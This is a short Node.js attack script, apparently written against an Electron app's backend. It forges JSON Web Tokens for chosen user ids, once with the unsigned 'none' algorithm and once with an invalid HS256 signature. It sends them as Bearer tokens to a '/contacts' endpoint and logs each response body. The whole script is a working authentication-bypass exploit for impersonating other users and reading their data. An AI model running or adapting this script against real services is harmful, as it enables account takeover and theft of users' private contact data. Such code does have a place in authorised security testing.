const native = require('./asar/electron/native-loader.js');
function b64url(s){return Buffer.from(s).toString('base64').replace(/=/g,'').replace(/\+/g,'-').replace(/\//g,'_')}
async function req(host,port,tok){
 const hdr='Authorization: Bearer '+tok+'\r\n';
 try{const r=await native.netRequest(host,port,'GET','/contacts',hdr,Buffer.alloc(0)); console.log('TOK', tok, 'status', r.status, 'body', (r.body||Buffer.alloc(0)).toString().slice(0,1000).replace(/\n/g,'\\n'));}
 catch(e){console.log('ERR', e.message)}
}
async function main(){const [host,portS]=process.argv.slice(2); const port=Number(portS);
 const payloads=[{uid:1,usr:'sexygirl_419324',exp:2000000000,iat:1783130000},{uid:8,usr:'aaaa_a9014a',exp:2000000000,iat:1783130000}];
 for(const p of payloads){
  await req(host,port,b64url(JSON.stringify({alg:'none',typ:'JWT'}))+'.'+b64url(JSON.stringify(p))+'.');
  await req(host,port,b64url(JSON.stringify({alg:'HS256',typ:'JWT'}))+'.'+b64url(JSON.stringify(p))+'.invalidsig');
 }
}
main();
